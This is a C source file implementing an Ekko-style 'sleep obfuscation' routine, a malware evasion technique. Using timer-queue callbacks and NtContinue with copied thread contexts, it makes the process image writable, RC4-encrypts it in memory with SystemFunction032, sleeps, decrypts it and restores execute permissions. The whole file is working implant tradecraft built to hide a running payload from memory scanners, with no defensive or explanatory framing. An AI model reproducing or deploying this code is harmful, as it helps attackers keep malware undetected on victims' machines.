#include "SleepObfuscation.h"

// Refrence: Ekko

VOID RC4SleepObfuscation
(
	_In_ DWORD SleepTime
)
{

	CONTEXT ThreadContext		= { 0 };
	CONTEXT SleepObf[6]			= { 0 };

	HANDLE	TimerHandle			= NULL;
	HANDLE	QueueHandle			= NULL;
	HANDLE	EventHandle			= NULL;

	DWORD	OldProtection		= 0;
	DWORD	Time				= 0;

	LOADAPI(PVOID, NtContinue, "Ntdll");
	LOADAPI(PVOID, SystemFunction032, "Advapi32");

	PVOID	ImageBase	= GetModuleHandle(NULL);
	DWORD	ImageSize	= ((PIMAGE_NT_HEADERS64)((ULONG_PTR)ImageBase + ((PIMAGE_DOS_HEADER)ImageBase)->e_lfanew))->OptionalHeader.SizeOfImage;


	BYTE	Rc4Key[16]	= { 0x55, 0x55, 0x55, 0x55, 0x55, 0x55, 0x55, 0x55, 0x55, 0x55, 0x55, 0x55, 0x55, 0x55, 0x55, 0x55 };
	USTRING Key			= { .Buffer = (PUCHAR)&Rc4Key };		Key.Length	= Key.MaximumLength		= sizeof(Rc4Key);
	USTRING Data		= { .Buffer = (PUCHAR)ImageBase };		Data.Length = Data.MaximumLength	= ImageSize;


	EventHandle = CreateEventW(0, 0, 0, 0);
	QueueHandle = CreateTimerQueue();


	if (CreateTimerQueueTimer(&TimerHandle, QueueHandle, (WAITORTIMERCALLBACK)RtlCaptureContext, &ThreadContext, 0, 0, WT_EXECUTEINTIMERTHREAD))
	{

		WaitForSingleObject(EventHandle, 100);

		for (int i = 0; i < 6; i++)
		{
			RtlCopyMemory(&SleepObf[i], &ThreadContext, sizeof(CONTEXT));
			SleepObf[i].Rsp -= sizeof(PVOID);
		}

		SETUP_ARGS4(SleepObf, 0, VirtualProtect, ImageBase, ImageSize, PAGE_READWRITE, &OldProtection);

		SETUP_ARGS2(SleepObf, 1, SystemFunction032, &Data, &Key);

		SETUP_ARGS2(SleepObf, 2, WaitForSingleObject, NtCurrentProcess(), SleepTime);

		SETUP_ARGS2(SleepObf, 3, SystemFunction032, &Data, &Key);

		SETUP_ARGS4(SleepObf, 4, VirtualProtect, ImageBase, ImageSize, PAGE_EXECUTE_READWRITE, &OldProtection);

		SETUP_ARGS1(SleepObf, 5, SetEvent, EventHandle);

		for (int i = 0; i < 6; i++)
		{
			CreateTimerQueueTimer(&TimerHandle, QueueHandle, NtContinue, &SleepObf[i], Time += 100, 0, WT_EXECUTEINTIMERTHREAD);
		}

		WaitForSingleObject(EventHandle, INFINITE);

	}

	DeleteTimerQueue(QueueHandle);
}